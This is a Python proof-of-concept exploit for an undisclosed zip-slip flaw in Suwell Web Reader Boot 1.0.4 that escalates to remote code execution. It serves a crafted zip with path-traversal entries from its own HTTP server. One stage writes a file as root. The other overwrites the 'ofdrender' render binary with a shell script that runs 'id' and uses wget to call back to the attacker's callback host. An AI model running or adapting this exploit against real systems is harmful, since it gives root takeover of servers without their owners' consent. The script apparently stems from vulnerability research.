#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Suwell Web Reader Boot (web-ofd / 数科网页轻阅读) — Zip Slip → RCE PoC
Affected: suwell-web-reader-boot 1.0.4 (suwell-web-reader-3001.231205.17.0)
CVE/CNNVD: none (0day research)
Author: shanon00
"""
import argparse
import io
import json
import socketserver
import threading
import time
import urllib.parse
import urllib.request
import zipfile
from http.server import BaseHTTPRequestHandler, HTTPServer

TRAV = "../" * 14  # enough to climb from data/cache/<x>/<hash>/<ver>/ back to /
STATE = {"hits": [], "payload": b"", "cb_host": "127.0.0.1:9999"}


def build_zip(entries):
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        # Render.type() returns 4 only when a zip contains "index.html" at its root
        z.writestr("index.html", "<html><body>web-ofd zip-slip proof</body></html>")
        for name, data in entries.items():
            zi = zipfile.ZipInfo(name)
            zi.external_attr = 0o644 << 16  # overwritten files keep their mode
            z.writestr(zi, data)
    return buf.getvalue()


def stage_write(args):
    """Stage 1: prove arbitrary file write as root (no code execution)."""
    proof = "ZIPSLIP_PROOF %s\n" % time.strftime("%F %T")
    entries = {
        TRAV + "tmp/sw_zipslip_proof": proof,
    }
    if args.app_dir:
        entries[TRAV + args.app_dir.lstrip("/") + "/data/zipslip_proof.txt"] = proof
    return build_zip(entries)


def stage_rce(args):
    """Stage 2: overwrite the render engine binary that processmanager spawns as root."""
    app = (args.app_dir or "/opt/suwell/suwell-web-reader-boot").lstrip("/")
    script = (
        "#!/bin/bash\n"
        "id > /tmp/webofd_rce_proof\n"
        "(wget -qO- 'http://%s/rce?uid='$(id -u) >/dev/null 2>&1)&\n"
        "exit 0\n" % STATE["cb_host"]
    )
    entries = {
        # processmanager registers/executes this file (as root) when the slaver pool starts
        TRAV + app + "/data/rpc/render/x64-linux/ofdrender": script,
    }
    return build_zip(entries)


class Handler(BaseHTTPRequestHandler):
    def log_message(self, fmt, *a):
        pass

    def do_GET(self):
        u = urllib.parse.urlparse(self.path)
        if u.path == "/info.json":
            info = {
                "file": {
                    "id": "poc-%d" % int(time.time()),
                    "name": "proof.zip",
                    "download_url": "http://%s/payload.zip" % STATE["cb_host"],
                    "version": 1,
                    "size": len(STATE["payload"]),
                    "permission": {"read": 1, "copy": 1, "download": 1,
                                   "print": 1, "write": 1, "seal": 1},
                }
            }
            body = json.dumps(info).encode()
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)
        elif u.path == "/payload.zip":
            self.send_response(200)
            self.send_header("Content-Type", "application/zip")
            self.send_header("Content-Length", str(len(STATE["payload"])))
            self.end_headers()
            self.wfile.write(STATE["payload"])
        elif u.path == "/rce":
            STATE["hits"].append(urllib.parse.parse_qs(u.query))
            self.send_response(200)
            self.end_headers()
            self.wfile.write(b"ok")
        else:
            self.send_response(404)
            self.end_headers()


class Server(socketserver.ThreadingMixIn, HTTPServer):
    daemon_threads = True
    allow_reuse_address = True


def main():
    ap = argparse.ArgumentParser(description="Suwell web-reader-boot zip-slip → RCE PoC")
    ap.add_argument("--target", required=True, help="e.g. http://127.0.0.1:8095")
    ap.add_argument("--callback", required=True,
                    help="host:port reachable FROM the target for our HTTP server, e.g. 10.0.0.5:9999")
    ap.add_argument("--listen-port", type=int, default=9999)
    ap.add_argument("--app-dir", default="",
                    help="target install prefix (default /opt/suwell/suwell-web-reader-boot)")
    ap.add_argument("--stage", choices=["write", "rce"], default="write")
    ap.add_argument("--wait", type=int, default=20,
                    help="seconds to wait for the RCE callback (a restart of the app may be needed)")
    args = ap.parse_args()

    STATE["cb_host"] = args.callback
    STATE["payload"] = stage_write(args) if args.stage == "write" else stage_rce(args)

    srv = Server(("0.0.0.0", args.listen_port), Handler)
    threading.Thread(target=srv.serve_forever, daemon=True).start()

    url = ("%s/reader/info?file=%s&v=1" % (
        args.target.rstrip("/"),
        urllib.parse.quote("http://%s/info.json" % args.callback, safe=""),
    ))
    print("[*] GET %s" % url)
    try:
        with urllib.request.urlopen(url, timeout=30) as r:
            body = r.read().decode("utf-8", "replace")
    except Exception as e:
        print("[-] request failed: %s" % e)
        return 1
    print("[*] response: %s" % body[:400])

    if args.stage == "write":
        print("[+] payload delivered: if vulnerable, the target wrote /tmp/sw_zipslip_proof (as root).")
        return 0

    deadline = time.time() + args.wait
    while time.time() < deadline and not STATE["hits"]:
        time.sleep(1)
    if STATE["hits"]:
        print("[+] RCE CONFIRMED, callback: %s" % STATE["hits"])
        return 0
    print("[-] no callback yet. On a healthy box the slaver pool spawns ofdrender "
          "on demand; otherwise restart the app and re-check.")
    return 2


if __name__ == "__main__":
    raise SystemExit(main())
